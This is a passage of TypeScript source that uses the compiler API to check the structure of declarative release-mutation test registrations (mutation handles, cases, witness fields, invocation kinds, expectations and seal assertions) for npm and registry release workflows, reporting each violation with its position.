              problems.push(
                `release mutation declarative registerMutation requires one literal first/all mode at ${position.line + 1}:${position.character + 1}`
              );
            } else if (mode.text === "all") declarativeAll++;
            else declarativeFirst++;
            const source = descriptorProperty("source")[0]?.initializer;
            if (
              descriptorProperty("source").length !== 1 ||
              source === undefined ||
              !ts.isIdentifier(source) ||
              (!declarativeSourceHandles.has(source.text) && !declarativeMutationHandles.has(source.text))
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(descriptor.getStart(sourceFile));
              problems.push(
                `release mutation declarative descriptor source must be one explicit registered handle at ${position.line + 1}:${position.character + 1}`
              );
            }
            const passiveString = (value: ts.Expression | undefined): boolean =>
              value !== undefined &&
              (ts.isStringLiteral(value) ||
                ts.isNoSubstitutionTemplateLiteral(value) ||
                ts.isIdentifier(value) ||
                (ts.isTemplateExpression(value) &&
                  value.templateSpans.every((span) => ts.isIdentifier(span.expression))));
            const exactM151TokenDeltaWitnessAnchor = (value: ts.Expression | undefined): boolean =>
              value !== undefined &&
              value.getText(sourceFile) === "MCPB_EXACT_NPM_PUBLISH.slice(0, 512)" &&
              ts.isCallExpression(value) &&
              value.questionDotToken === undefined &&
              value.typeArguments === undefined &&
              value.arguments.length === 2 &&
              ts.isPropertyAccessExpression(value.expression) &&
              value.expression.questionDotToken === undefined &&
              ts.isIdentifier(value.expression.expression) &&
              value.expression.expression.text === "MCPB_EXACT_NPM_PUBLISH" &&
              value.expression.name.text === "slice" &&
              value.arguments[0] !== undefined &&
              ts.isNumericLiteral(value.arguments[0]) &&
              value.arguments[0].text === "0" &&
              value.arguments[1] !== undefined &&
              ts.isNumericLiteral(value.arguments[1]) &&
              value.arguments[1].text === "512";
            const needle = descriptorProperty("needle")[0]?.initializer;
            if (descriptorProperty("needle").length !== 1 || !passiveString(needle)) {
              const position = sourceFile.getLineAndCharacterOfPosition(descriptor.getStart(sourceFile));
              problems.push(
                `release mutation declarative descriptor needle must be one passive identifier/string value at ${position.line + 1}:${position.character + 1}`
              );
            }
            const replacement = descriptorProperty("replacement")[0]?.initializer;
            if (
              descriptorProperty("replacement").length !== 1 ||
              !passiveString(replacement) ||
              (replacement !== undefined &&
                ts.isIdentifier(replacement) &&
                !declarativeMutationHandles.has(replacement.text))
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(descriptor.getStart(sourceFile));
              problems.push(
                `release mutation declarative descriptor replacement must be one passive string value or mutation handle at ${position.line + 1}:${position.character + 1}`
              );
            }
            const expectedOccurrences = descriptorProperty("expectedOccurrences")[0]?.initializer;
            if (
              descriptorProperty("expectedOccurrences").length !== 1 ||
              expectedOccurrences === undefined ||
              !ts.isNumericLiteral(expectedOccurrences) ||
              !Number.isSafeInteger(Number(expectedOccurrences.text)) ||
              Number(expectedOccurrences.text) <= 0
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(descriptor.getStart(sourceFile));
              problems.push(
                `release mutation declarative descriptor expectedOccurrences must be one positive safe integer literal at ${position.line + 1}:${position.character + 1}`
              );
            }
            const witness = descriptorProperty("witness")[0]?.initializer;
            if (
              descriptorProperty("witness").length !== 1 ||
              witness === undefined ||
              !ts.isObjectLiteralExpression(witness)
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(descriptor.getStart(sourceFile));
              problems.push(
                `release mutation declarative descriptor witness must be one literal object at ${position.line + 1}:${position.character + 1}`
              );
            } else {
              const witnessProperty = (name: string): ts.PropertyAssignment[] =>
                witness.properties.filter(
                  (property): property is ts.PropertyAssignment =>
                    ts.isPropertyAssignment(property) &&
                    ((ts.isIdentifier(property.name) && property.name.text === name) ||
                      (ts.isStringLiteral(property.name) && property.name.text === name))
                );
              const witnessPropertyNames = witness.properties.map((property) => {
                if (!ts.isPropertyAssignment(property)) return null;
                if (ts.isIdentifier(property.name) || ts.isStringLiteral(property.name)) return property.name.text;
                return null;
              });
              if (
                witnessPropertyNames.some((name) => name === null) ||
                witnessPropertyNames.length !== 4 ||
                new Set(witnessPropertyNames).size !== witnessPropertyNames.length ||
                !["kind", "anchor", "before", "after"].every((name) => witnessPropertyNames.includes(name))
              ) {
                const position = sourceFile.getLineAndCharacterOfPosition(witness.getStart(sourceFile));
                problems.push(
                  `release mutation declarative witness requires exact passive kind/anchor/before/after fields at ${position.line + 1}:${position.character + 1}`
                );
              }
              const witnessKind = witnessProperty("kind")[0]?.initializer;
              if (
                witnessProperty("kind").length !== 1 ||
                witnessKind === undefined ||
                !ts.isStringLiteral(witnessKind) ||
                (witnessKind.text !== "token" && witnessKind.text !== "line")
              ) {
                const position = sourceFile.getLineAndCharacterOfPosition(witness.getStart(sourceFile));
                problems.push(
                  `release mutation declarative witness kind must be one token/line literal at ${position.line + 1}:${position.character + 1}`
                );
              }
              const witnessAnchor = witnessProperty("anchor")[0]?.initializer;
              const witnessAnchorIsExact =
                id !== undefined && ts.isStringLiteral(id) && id.text === "release.m151"
                  ? exactM151TokenDeltaWitnessAnchor(witnessAnchor)
                  : passiveString(witnessAnchor);
              if (witnessProperty("anchor").length !== 1 || !witnessAnchorIsExact) {
                const position = sourceFile.getLineAndCharacterOfPosition(witness.getStart(sourceFile));
                problems.push(
                  `release mutation declarative witness anchor must be one passive identifier/string value, ` +
                    `with release.m151 fixed to exact MCPB_EXACT_NPM_PUBLISH.slice(0, 512) at ` +
                    `${position.line + 1}:${position.character + 1}`
                );
              }
              const before = witnessProperty("before")[0]?.initializer;
              const after = witnessProperty("after")[0]?.initializer;
              const nonNegativeSafeLiteral = (value: ts.Expression | undefined): value is ts.NumericLiteral =>
                value !== undefined &&
                ts.isNumericLiteral(value) &&
                Number.isSafeInteger(Number(value.text)) &&
                Number(value.text) >= 0;
              if (
                witnessProperty("before").length !== 1 ||
                witnessProperty("after").length !== 1 ||
                !nonNegativeSafeLiteral(before) ||
                !nonNegativeSafeLiteral(after) ||
                Number(before.text) === Number(after.text)
              ) {
                const position = sourceFile.getLineAndCharacterOfPosition(witness.getStart(sourceFile));
                problems.push(
                  `release mutation declarative witness counts must be different non-negative safe integer literals at ${position.line + 1}:${position.character + 1}`
                );
              }
            }
          }
        } else {
          lastDeclarativeRegistrationEnd = Math.max(lastDeclarativeRegistrationEnd, parent.end);
          const descriptor = parent.arguments[0];
          const statement =
            ts.isExpressionStatement(parent.parent) && parent.parent.expression === parent ? parent.parent : null;
          const isTopLevel = statement !== null && matrixCallback !== null && statement.parent === matrixCallback.body;
          if (
            parent.arguments.length !== 1 ||
            descriptor === undefined ||
            !ts.isObjectLiteralExpression(descriptor) ||
            !isTopLevel
          ) {
            const position = sourceFile.getLineAndCharacterOfPosition(start);
            problems.push(
              `release mutation declarative registerCase requires one top-level expression call with an object and literal id at ${position.line + 1}:${position.character + 1}`
            );
          } else {
            const idProperties = descriptor.properties.filter(
              (property): property is ts.PropertyAssignment =>
                ts.isPropertyAssignment(property) &&
                ((ts.isIdentifier(property.name) && property.name.text === "id") ||
                  (ts.isStringLiteral(property.name) && property.name.text === "id"))
            );
            const id = idProperties[0]?.initializer;
            if (idProperties.length !== 1 || id === undefined || !ts.isStringLiteral(id)) {
              const position = sourceFile.getLineAndCharacterOfPosition(start);
              problems.push(
                `release mutation declarative registerCase requires one object with a literal id at ${position.line + 1}:${position.character + 1}`
              );
            } else {
              if (declarativeCaseIds.has(id.text)) {
                problems.push(`release mutation declarative duplicate case id ${id.text}`);
              }
              declarativeCaseIds.add(id.text);
            }
            declarativeCases++;
            declarativeCaseDescriptors.push(descriptor);
          }
        }
      }
    }
    if (inProjectMatrix && declarativeStatusProperty !== null && ts.isPropertyAccessExpression(node)) {
      const exactReceiver =
        ts.isIdentifier(node.expression) &&
        node.expression.text === "releaseMutationPlan" &&
        node.questionDotToken === undefined;
      if (!exactReceiver) {
        const position = sourceFile.getLineAndCharacterOfPosition(start);
        problems.push(
          `release mutation declarative ${declarativeStatusProperty} must be one direct property read on releaseMutationPlan at ${position.line + 1}:${position.character + 1}`
        );
      } else if (declarativeStatusProperty === "phase") {
        declarativePhaseReads.push(node);
      } else if (declarativeStatusProperty === "caseExecutions") {
        declarativeCaseExecutionReads.push(node);
      } else {
        declarativeExpectationExecutionReads.push(node);
      }
    }
    ts.forEachChild(node, visitCalls);
  };
  visitCalls(sourceFile);

  for (const descriptor of declarativeCaseDescriptors) {
    const properties = (name: string): ts.PropertyAssignment[] =>
      descriptor.properties.filter(
        (property): property is ts.PropertyAssignment =>
          ts.isPropertyAssignment(property) &&
          ((ts.isIdentifier(property.name) && property.name.text === name) ||
            (ts.isStringLiteral(property.name) && property.name.text === name))
      );
    const root = properties("root")[0]?.initializer;
    const checks = properties("checks")[0]?.initializer;
    const casePropertyNames = descriptor.properties.map((property) => {
      if (!ts.isPropertyAssignment(property)) return null;
      if (ts.isIdentifier(property.name) || ts.isStringLiteral(property.name)) return property.name.text;
      return null;
    });
    if (
      casePropertyNames.length !== 3 ||
      new Set(casePropertyNames).size !== 3 ||
      !["id", "root", "checks"].every((name) => casePropertyNames.includes(name))
    ) {
      const position = sourceFile.getLineAndCharacterOfPosition(descriptor.getStart(sourceFile));
      problems.push(
        `release mutation declarative registerCase requires exact id/root/checks properties at ${position.line + 1}:${position.character + 1}`
      );
    }
    let rootHandle: string | null = null;
    if (properties("root").length !== 1 || root === undefined || !ts.isIdentifier(root)) {
      const position = sourceFile.getLineAndCharacterOfPosition(descriptor.getStart(sourceFile));
      problems.push(
        `release mutation declarative registerCase requires one explicit mutation-handle root at ${position.line + 1}:${position.character + 1}`
      );
    } else if (!declarativeMutationHandles.has(root.text)) {
      const position = sourceFile.getLineAndCharacterOfPosition(root.getStart(sourceFile));
      const detail = declarativeSourceHandles.has(root.text)
        ? "source handle cannot be a case root"
        : "unknown root handle";
      problems.push(
        `release mutation declarative ${detail} ${root.text} at ${position.line + 1}:${position.character + 1}`
      );
    } else {
      rootHandle = root.text;
      if (declarativeCaseRoots.has(rootHandle)) {
        problems.push(`release mutation declarative duplicate case root ${rootHandle}`);
      }
      declarativeCaseRoots.add(rootHandle);
    }
    if (
      properties("checks").length !== 1 ||
      checks === undefined ||
      !ts.isArrayLiteralExpression(checks) ||
      checks.elements.length === 0
    ) {
      const position = sourceFile.getLineAndCharacterOfPosition(descriptor.getStart(sourceFile));
      problems.push(
        `release mutation declarative registerCase requires one non-empty literal checks array at ${position.line + 1}:${position.character + 1}`
      );
      continue;
    }
    if (rootHandle !== null) {
      declarativeCaseExecutionProfiles.push({ root: rootHandle, expectations: checks.elements.length });
    }
    const caseCheckSemantics = new Set<string>();
    for (const check of checks.elements) {
      if (!ts.isObjectLiteralExpression(check)) {
        const position = sourceFile.getLineAndCharacterOfPosition(check.getStart(sourceFile));
        problems.push(
          `release mutation declarative check must be one literal invoke/expectation pair at ${position.line + 1}:${position.character + 1}`
        );
        continue;
      }
      const checkProperty = (name: string): ts.PropertyAssignment[] =>
        check.properties.filter(
          (property): property is ts.PropertyAssignment =>
            ts.isPropertyAssignment(property) &&
            ((ts.isIdentifier(property.name) && property.name.text === name) ||
              (ts.isStringLiteral(property.name) && property.name.text === name))
        );
      const checkPropertyNames = check.properties.map((property) => {
        if (!ts.isPropertyAssignment(property)) return null;
        if (ts.isIdentifier(property.name) || ts.isStringLiteral(property.name)) return property.name.text;
        return null;
      });
      if (
        checkPropertyNames.length !== 2 ||
        new Set(checkPropertyNames).size !== 2 ||
        !["invoke", "expectation"].every((name) => checkPropertyNames.includes(name))
      ) {
        const position = sourceFile.getLineAndCharacterOfPosition(check.getStart(sourceFile));
        problems.push(
          `release mutation declarative check requires exact invoke/expectation pairing properties at ${position.line + 1}:${position.character + 1}`
        );
      }
      const invoke = checkProperty("invoke")[0]?.initializer;
      const expectation = checkProperty("expectation")[0]?.initializer;
      let invocationKind: DeclarativeInvocationKind | null = null;
      let invocationIdentity: string | null = null;
      if (checkProperty("invoke").length !== 1 || invoke === undefined || !ts.isObjectLiteralExpression(invoke)) {
        const position = sourceFile.getLineAndCharacterOfPosition(check.getStart(sourceFile));
        problems.push(
          `release mutation declarative check requires one literal invoke object at ${position.line + 1}:${position.character + 1}`
        );
      } else {
        const invocationProperties = (name: string): ts.PropertyAssignment[] =>
          invoke.properties.filter(
            (property): property is ts.PropertyAssignment =>
              ts.isPropertyAssignment(property) &&
              ((ts.isIdentifier(property.name) && property.name.text === name) ||
                (ts.isStringLiteral(property.name) && property.name.text === name))
          );
        const baseline = invocationProperties("baseline")[0]?.initializer;
        const mutant = invocationProperties("mutant")[0]?.initializer;
        const kind = invocationProperties("kind")[0]?.initializer;
        const invocationPropertyNames = invoke.properties.map((property) => {
          if (!ts.isPropertyAssignment(property)) return null;
          if (ts.isIdentifier(property.name) || ts.isStringLiteral(property.name)) return property.name.text;
          return null;
        });
        if (invocationProperties("kind").length !== 1 || kind === undefined || !ts.isStringLiteral(kind)) {
          const position = sourceFile.getLineAndCharacterOfPosition(invoke.getStart(sourceFile));
          problems.push(
            `release mutation declarative case invocation requires one literal kind at ${position.line + 1}:${position.character + 1}`
          );
        } else if (
          kind.text === "fixture.text" ||
          kind.text === "fixture.throw" ||
          kind.text === "npm.evaluator" ||
          kind.text === "npm.contract.release" ||
          kind.text === "npm.contract.integrity" ||
          kind.text === "npm.workflow" ||
          kind.text === "registry.evaluator" ||
          kind.text === "registry.step.run" ||
          kind.text === "registry.step.integrity"
        ) {
          invocationKind = kind.text;
          declarativeInvocationKinds.add(invocationKind);
        } else {
          const position = sourceFile.getLineAndCharacterOfPosition(kind.getStart(sourceFile));
          problems.push(
            `release mutation declarative case invocation kind must be one closed literal at ${position.line + 1}:${position.character + 1}`
          );
        }
        const expectedInvocationProperties =
          invocationKind === "fixture.text" ||
          invocationKind === "npm.evaluator" ||
          invocationKind === "npm.workflow" ||
          invocationKind === "registry.evaluator"
            ? ["kind", "baseline", "mutant"]
            : invocationKind === "fixture.throw"
              ? ["kind", "baseline", "mutant", "message"]
              : invocationKind === "registry.step.run" || invocationKind === "npm.contract.release"
                ? ["kind", "baseline", "mutant", "integrity"]
                : invocationKind === "registry.step.integrity"
                  ? ["kind", "baseline", "mutant", "run"]
                  : invocationKind === "npm.contract.integrity"
                    ? ["kind", "baseline", "mutant", "release"]
                    : null;
        if (
          invocationPropertyNames.some((name) => name === null) ||
          new Set(invocationPropertyNames).size !== invocationPropertyNames.length ||
          (expectedInvocationProperties !== null &&
            (invocationPropertyNames.length !== expectedInvocationProperties.length ||
              !expectedInvocationProperties.every((name) => invocationPropertyNames.includes(name))))
        ) {
          const position = sourceFile.getLineAndCharacterOfPosition(invoke.getStart(sourceFile));
          problems.push(
            `release mutation declarative case invocation has unexpected, missing, computed or duplicate properties at ${position.line + 1}:${position.character + 1}`
          );
        }
        if (
          invocationProperties("baseline").length !== 1 ||
          baseline === undefined ||
          !ts.isIdentifier(baseline) ||
          (!declarativeSourceHandles.has(baseline.text) && !declarativeMutationHandles.has(baseline.text)) ||
          baseline.text === rootHandle
        ) {
          const position = sourceFile.getLineAndCharacterOfPosition(invoke.getStart(sourceFile));
          problems.push(
            `release mutation declarative case invocation requires one explicit clean baseline handle distinct from its root at ${position.line + 1}:${position.character + 1}`
          );
        }
        if (
          invocationProperties("mutant").length !== 1 ||
          mutant === undefined ||
          !ts.isIdentifier(mutant) ||
          rootHandle === null ||
          mutant.text !== rootHandle
        ) {
          const position = sourceFile.getLineAndCharacterOfPosition(invoke.getStart(sourceFile));
          problems.push(
            `release mutation declarative case invocation mutant must be the exact case root handle at ${position.line + 1}:${position.character + 1}`
          );
        }
        if (invocationKind === "fixture.throw") {
          const message = invocationProperties("message")[0]?.initializer;
          if (
            invocationProperties("message").length !== 1 ||
            message === undefined ||
            !ts.isStringLiteral(message) ||
            message.text.length === 0
          ) {
            const position = sourceFile.getLineAndCharacterOfPosition(invoke.getStart(sourceFile));
            problems.push(
              `release mutation declarative fixture.throw invocation requires one non-empty literal message at ${position.line + 1}:${position.character + 1}`
            );
          }
        }
        const companionName =
          invocationKind === "registry.step.run"
            ? "integrity"
            : invocationKind === "registry.step.integrity"
              ? "run"
              : invocationKind === "npm.contract.release"
                ? "integrity"
                : invocationKind === "npm.contract.integrity"
                  ? "release"
                  : null;
        const companion = companionName === null ? undefined : invocationProperties(companionName)[0]?.initializer;
        let invocationCompanionHandle: string | null = null;
        if (companionName !== null) {
          if (
            invocationProperties(companionName).length !== 1 ||
            companion === undefined ||
            !ts.isIdentifier(companion) ||
            !declarativeSourceHandles.has(companion.text)
          ) {
            const position = sourceFile.getLineAndCharacterOfPosition(invoke.getStart(sourceFile));
            problems.push(
              `release mutation declarative ${invocationKind} invocation requires one exact registered source ${companionName} companion at ${position.line + 1}:${position.character + 1}`
            );
          } else invocationCompanionHandle = companion.text;
        }
        const invocationMessage = invocationProperties("message")[0]?.initializer;
        if (
          invocationKind !== null &&
          baseline !== undefined &&
          ts.isIdentifier(baseline) &&
          mutant !== undefined &&
          ts.isIdentifier(mutant) &&
          (invocationKind === "fixture.text" ||
            invocationKind === "npm.evaluator" ||
            invocationKind === "npm.workflow" ||
            invocationKind === "registry.evaluator" ||
            ((invocationKind === "registry.step.run" ||
              invocationKind === "registry.step.integrity" ||
              invocationKind === "npm.contract.release" ||
              invocationKind === "npm.contract.integrity") &&
              invocationCompanionHandle !== null) ||
            (invocationMessage !== undefined &&
              ts.isStringLiteral(invocationMessage) &&
              invocationMessage.text.length > 0))
        ) {
          invocationIdentity = JSON.stringify([
            invocationKind,
            baseline.text,
            mutant.text,
            invocationKind === "fixture.throw" &&
            invocationMessage !== undefined &&
            ts.isStringLiteral(invocationMessage)
              ? invocationMessage.text
              : null,
            invocationCompanionHandle
          ]);
        }
      }
      if (expectation === undefined || !ts.isObjectLiteralExpression(expectation)) {
        const position = sourceFile.getLineAndCharacterOfPosition(check.getStart(sourceFile));
        problems.push(
          `release mutation declarative check requires one literal expectation object at ${position.line + 1}:${position.character + 1}`
        );
        continue;
      }
      const expectationProperty = (name: string): ts.PropertyAssignment[] =>
        expectation.properties.filter(
          (property): property is ts.PropertyAssignment =>
            ts.isPropertyAssignment(property) &&
            ((ts.isIdentifier(property.name) && property.name.text === name) ||
              (ts.isStringLiteral(property.name) && property.name.text === name))
        );
      const expectationPropertyNames = expectation.properties.map((property) => {
        if (!ts.isPropertyAssignment(property)) return null;
        if (ts.isIdentifier(property.name) || ts.isStringLiteral(property.name)) return property.name.text;
        return null;
      });
      if (
        expectationPropertyNames.some((name) => name === null) ||
        new Set(expectationPropertyNames).size !== expectationPropertyNames.length
      ) {
        const position = sourceFile.getLineAndCharacterOfPosition(expectation.getStart(sourceFile));
        problems.push(
          `release mutation declarative expectation forbids spread, computed and duplicate properties at ${position.line + 1}:${position.character + 1}`
        );
      }
      const id = expectationProperty("id")[0]?.initializer;
      const kind = expectationProperty("kind")[0]?.initializer;
      if (
        expectationProperty("id").length !== 1 ||
        expectationProperty("kind").length !== 1 ||
        id === undefined ||
        !ts.isStringLiteral(id) ||
        kind === undefined ||
        !ts.isStringLiteral(kind)
      ) {
        const position = sourceFile.getLineAndCharacterOfPosition(expectation.getStart(sourceFile));
        problems.push(
          `release mutation declarative expectation must be one object with literal id/kind at ${position.line + 1}:${position.character + 1}`
        );
        continue;
      }
      const closedExpectationKinds = new Set(["problem", "equal", "not-equal", "regex"]);
      if (!closedExpectationKinds.has(kind.text)) {
        const position = sourceFile.getLineAndCharacterOfPosition(kind.getStart(sourceFile));
        problems.push(
          `release mutation declarative expectation kind must be one closed literal at ${position.line + 1}:${position.character + 1}`
        );
      } else {
        let semanticIdentity: string | null = null;
        const expectedExpectationProperties =
          kind.text === "problem"
            ? ["id", "kind", "problem"]
            : kind.text === "regex"
              ? ["id", "kind", "regex"]
              : ["id", "kind", "value"];
        if (
          expectationPropertyNames.length !== expectedExpectationProperties.length ||
          !expectedExpectationProperties.every((name) => expectationPropertyNames.includes(name))
        ) {
          const position = sourceFile.getLineAndCharacterOfPosition(expectation.getStart(sourceFile));
          problems.push(
            `release mutation declarative expectation ${id.text} has unexpected or missing closed fields at ${position.line + 1}:${position.character + 1}`
          );
        }
        if (kind.text === "problem") {
          const problem = expectationProperty("problem")[0]?.initializer;
          const exactProblemIdentity =
            invocationKind === "registry.evaluator"
              ? RELEASE_MUTATION_REGISTRY_PROBLEM
              : invocationKind === "registry.step.run" || invocationKind === "registry.step.integrity"
                ? RELEASE_MUTATION_REGISTRY_WORKFLOW_PROBLEM
                : invocationKind === "npm.evaluator" ||
                    invocationKind === "npm.contract.release" ||
                    invocationKind === "npm.contract.integrity" ||
                    invocationKind === "npm.workflow"
                  ? RELEASE_MUTATION_NPM_PROBLEM
                  : invocationKind === "fixture.throw"
                    ? "fixture.mutant-threw"
                    : null;
          if (
            expectationProperty("problem").length !== 1 ||
            problem === undefined ||
            !ts.isStringLiteral(problem) ||
            exactProblemIdentity === null ||
            problem.text !== exactProblemIdentity
          ) {
            const position = sourceFile.getLineAndCharacterOfPosition(expectation.getStart(sourceFile));
            problems.push(
              `release mutation declarative problem expectation ${id.text} requires one exact problem identity at ${position.line + 1}:${position.character + 1}`
            );
          } else semanticIdentity = JSON.stringify([kind.text, problem.text]);
        } else if (kind.text === "regex") {
          const regex = expectationProperty("regex")[0]?.initializer;
          if (
            expectationProperty("regex").length !== 1 ||
            regex === undefined ||
            !ts.isStringLiteral(regex) ||
            regex.text !== "fixture.omega-token"
          ) {
            const position = sourceFile.getLineAndCharacterOfPosition(expectation.getStart(sourceFile));
            problems.push(
              `release mutation declarative regex expectation ${id.text} requires one named regex identity at ${position.line + 1}:${position.character + 1}`
            );
          } else semanticIdentity = JSON.stringify([kind.text, regex.text]);
        } else {
          const value = expectationProperty("value")[0]?.initializer;
          if (expectationProperty("value").length !== 1 || value === undefined || !ts.isStringLiteral(value)) {
            const position = sourceFile.getLineAndCharacterOfPosition(expectation.getStart(sourceFile));
            problems.push(
              `release mutation declarative ${kind.text} expectation ${id.text} requires one literal string value at ${position.line + 1}:${position.character + 1}`
            );
          } else semanticIdentity = JSON.stringify([kind.text, value.text]);
        }
        if (semanticIdentity !== null) {
          const checkSemanticIdentity =
            invocationIdentity === null ? null : JSON.stringify([invocationIdentity, semanticIdentity]);
          if (checkSemanticIdentity !== null && caseCheckSemantics.has(checkSemanticIdentity)) {
            problems.push(`release mutation declarative expectation ${id.text} duplicates one case semantic check`);
          } else if (checkSemanticIdentity !== null) caseCheckSemantics.add(checkSemanticIdentity);
        }
        if (
          (invocationKind === "fixture.text" && kind.text === "problem") ||
          (invocationKind !== null && invocationKind !== "fixture.text" && kind.text !== "problem")
        ) {
          const position = sourceFile.getLineAndCharacterOfPosition(expectation.getStart(sourceFile));
          problems.push(
            `release mutation declarative expectation ${id.text} is incompatible with ${invocationKind} at ${position.line + 1}:${position.character + 1}`
          );
        }
      }
      if (declarativeExpectationIds.has(id.text)) {
        problems.push(`release mutation declarative duplicate expectation id ${id.text}`);
      }
      declarativeExpectationIds.add(id.text);
    }
  }

  if (firstDefinitions !== 1 || allDefinitions !== 1) {
    problems.push(
      `release mutation helper definitions expected 1 first / 1 all, found ${firstDefinitions} first / ${allDefinitions} all`
    );
  }
  const selfCount = selfFirst + selfAll;
  if (selfCount !== RELEASE_MUTATION_SELF_CONTROL_COUNT) {
    problems.push(
      `release mutation self-controls expected ${RELEASE_MUTATION_SELF_CONTROL_COUNT}, found ${selfCount} (${selfFirst} first / ${selfAll} all)`
    );
  }
  const hybridFirst = projectFirst + declarativeFirst;
  const hybridAll = projectAll + declarativeAll;
  const declarativeRegistrations = declarativeSources + declarativeFirst + declarativeAll + declarativeCases;
  const exactPlanInventories = declarativePlanInventories.filter(
    (inventory) =>
      inventory.structurallyValid &&
      inventory.total === declarativeFirst + declarativeAll &&
      inventory.first === declarativeFirst &&
      inventory.all === declarativeAll &&
      inventory.cases === declarativeCases &&
      inventory.expectations === declarativeExpectationIds.size &&
      inventory.roots === declarativeCaseRoots.size &&
      inventory.dependencyOnly === declarativeMutationHandles.size - declarativeCaseRoots.size
  ).length;
  if (declarativeRegistrations > 0 && (declarativePlanBindings !== 1 || exactPlanInventories !== 1)) {
    problems.push(
      `release mutation declarative registrations require one top-level const releaseMutationPlan whose literal mutation/topology inventory matches the declarative subset ${declarativeFirst + declarativeAll}/${declarativeFirst}/${declarativeAll}/${declarativeCases}/${declarativeExpectationIds.size}/${declarativeCaseRoots.size}/${declarativeMutationHandles.size - declarativeCaseRoots.size}; found ${declarativePlanBindings} binding(s), ${exactPlanInventories} exact`
    );
  }
  if (
    declarativeRegistrations > 0 &&
    (releaseIntegrityAliasBindings !== 1 || exactReleaseIntegrityAliasBindings !== 1)
  ) {
    problems.push(
      `release mutation declarative script.release-integrity alias must be one top-level const releaseIntegrityText = mcpbInputs.integrity; found ${releaseIntegrityAliasBindings} binding(s), ${exactReleaseIntegrityAliasBindings} exact`
    );
  }
  const requiresRegistryEvaluatorAdapter = declarativeInvocationKinds.has("registry.evaluator");
  const requiresRegistryStepAdapter =
    declarativeInvocationKinds.has("registry.step.run") || declarativeInvocationKinds.has("registry.step.integrity");
  const requiresNpmContractAdapter =
    declarativeInvocationKinds.has("npm.contract.release") || declarativeInvocationKinds.has("npm.contract.integrity");
  const requiresNpmEvaluatorAdapter = declarativeInvocationKinds.has("npm.evaluator");
  const requiresNpmWorkflowAdapter = declarativeInvocationKinds.has("npm.workflow");
  const exactExecutionAdapterArguments = (call: ts.CallExpression, offset: number): boolean => {
    if (
      !requiresRegistryEvaluatorAdapter &&
      !requiresRegistryStepAdapter &&
      !requiresNpmContractAdapter &&
      !requiresNpmEvaluatorAdapter &&
      !requiresNpmWorkflowAdapter
    ) {
      return call.arguments.length === offset;
    }
    return (
      call.arguments.length === offset + 1 &&
      exactReleaseOracleAdapterObject(
        call.arguments[offset],
        requiresRegistryEvaluatorAdapter,
        requiresRegistryStepAdapter,
        requiresNpmContractAdapter,
        requiresNpmEvaluatorAdapter,
        requiresNpmWorkflowAdapter
      )
    );
  };
  const requiredAdapterNames = [
    ...(requiresRegistryEvaluatorAdapter ? [RELEASE_MUTATION_REGISTRY_ADAPTER_PROPERTY] : []),
    ...(requiresRegistryStepAdapter ? [RELEASE_MUTATION_REGISTRY_STEP_ADAPTER_PROPERTY] : []),
    ...(requiresNpmContractAdapter ? [RELEASE_MUTATION_NPM_ADAPTER_PROPERTY] : []),
    ...(requiresNpmEvaluatorAdapter ? [RELEASE_MUTATION_NPM_EVALUATOR_ADAPTER_PROPERTY] : []),
    ...(requiresNpmWorkflowAdapter ? [RELEASE_MUTATION_NPM_WORKFLOW_ADAPTER_PROPERTY] : [])
  ];
  const requiredAdapterDescription =
    requiredAdapterNames.length === 0
      ? "zero adapter arguments without closed production invocations"
      : `one exact literal ${requiredAdapterNames.join("/")} adapter object`;
  for (const execute of declarativeExecuteCalls) {
    if (!exactExecutionAdapterArguments(execute, 0)) {
      const position = sourceFile.getLineAndCharacterOfPosition(execute.getStart(sourceFile));
      problems.push(
        `release mutation declarative execute requires ${requiredAdapterDescription} at ${position.line + 1}:${position.character + 1}`
      );
    }
  }
  for (const executeThrough of declarativeExecuteThroughCalls) {
    const boundary = executeThrough.arguments[0];
    if (boundary === undefined || !ts.isIdentifier(boundary) || !exactExecutionAdapterArguments(executeThrough, 1)) {
      const position = sourceFile.getLineAndCharacterOfPosition(executeThrough.getStart(sourceFile));
      problems.push(
        `release mutation declarative executeThrough requires one literal case-root boundary and ${requiredAdapterDescription} at ${position.line + 1}:${position.character + 1}`
      );
    }
  }
  if (declarativeRegistrations > 0) {
    const seal = declarativeSealCalls[0];
    let exactLifecycle = declarativeSealCalls.length === 1;
    if (seal !== undefined && matrixCallback !== null && ts.isBlock(matrixCallback.body)) {
      const sealDeclaration =
        ts.isVariableDeclaration(seal.parent) && seal.parent.initializer === seal ? seal.parent : null;
      const sealList =
        sealDeclaration !== null && ts.isVariableDeclarationList(sealDeclaration.parent)
          ? sealDeclaration.parent
          : null;
      const sealStatement = sealList !== null && ts.isVariableStatement(sealList.parent) ? sealList.parent : null;
      const statements = matrixCallback.body.statements;
      const sealIndex = sealStatement === null ? -1 : statements.indexOf(sealStatement);
      const assertionStatement = sealIndex >= 0 ? statements[sealIndex + 1] : undefined;
      const assertionCall =
        assertionStatement !== undefined &&
        ts.isExpressionStatement(assertionStatement) &&
        ts.isCallExpression(assertionStatement.expression)
          ? assertionStatement.expression
          : null;
      const matcher =
        assertionCall !== null && ts.isPropertyAccessExpression(assertionCall.expression)
          ? assertionCall.expression
          : null;
      const expectCall = matcher !== null && ts.isCallExpression(matcher.expression) ? matcher.expression : null;
      const exactCleanSealAssertion =
        assertionCall !== null &&
        assertionCall.questionDotToken === undefined &&
        matcher !== null &&
        matcher.questionDotToken === undefined &&
        matcher.name.text === "toEqual" &&
        expectCall !== null &&
        expectCall.questionDotToken === undefined &&
        ts.isIdentifier(expectCall.expression) &&
        expectCall.expression.text === "expect" &&
        expectCall.arguments.length === 1 &&
        expectCall.arguments[0] !== undefined &&
        ts.isIdentifier(expectCall.arguments[0]) &&
        expectCall.arguments[0].text === "releaseMutationProblems" &&
        assertionCall.arguments.length === 1 &&
        assertionCall.arguments[0] !== undefined &&
        ts.isArrayLiteralExpression(assertionCall.arguments[0]) &&
        assertionCall.arguments[0].elements.length === 0;
      const exactStatusAssertion = (
        statement: ts.Statement | undefined,
        access: ts.PropertyAccessExpression | undefined,
        expected: string | number
      ): boolean => {
        if (statement === undefined || access === undefined || !ts.isExpressionStatement(statement)) return false;
        const call = ts.isCallExpression(statement.expression) ? statement.expression : null;
        const statusMatcher = call !== null && ts.isPropertyAccessExpression(call.expression) ? call.expression : null;
        const statusExpectCall =
          statusMatcher !== null && ts.isCallExpression(statusMatcher.expression) ? statusMatcher.expression : null;
